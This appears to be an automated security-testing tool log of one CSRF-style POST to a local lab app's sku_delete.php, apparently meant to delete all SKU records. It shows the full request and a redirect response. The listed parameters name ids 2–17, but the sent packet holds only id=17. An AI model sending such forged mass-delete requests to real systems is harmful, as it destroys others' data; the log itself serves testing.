# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-8
- **Identifier**: csrf_delete_all_sku
- **Call ID**: 3EehsDcjWbeE2WnsLgitWAHOAWw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: id=2&id=4&id=5&id=6&id=7&id=8&id=9&id=10&id=11&id=12&id=13&id=14&id=15&id=16&id=17
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_delete.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_delete.php)
[info] request packet (257 bytes):
POST /sku_delete.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

id=17
[info] remote 127.0.0.1:8081 is open
[info] dns: 178ns, connect: 290.122µs, server: 5.785993ms, total: 6.379722ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:257] saved to /home/djx/yakit-projects/temp/http-request-3131073927.txt
[info] response packet [size:202] saved to /home/djx/yakit-projects/temp/http-response-1050077732.txt
[info] response packet (202 bytes):
HTTP/1.1 302 Found
Date: Thu, 04 Jun 2026 03:52:26 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Location: sku_system.php
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
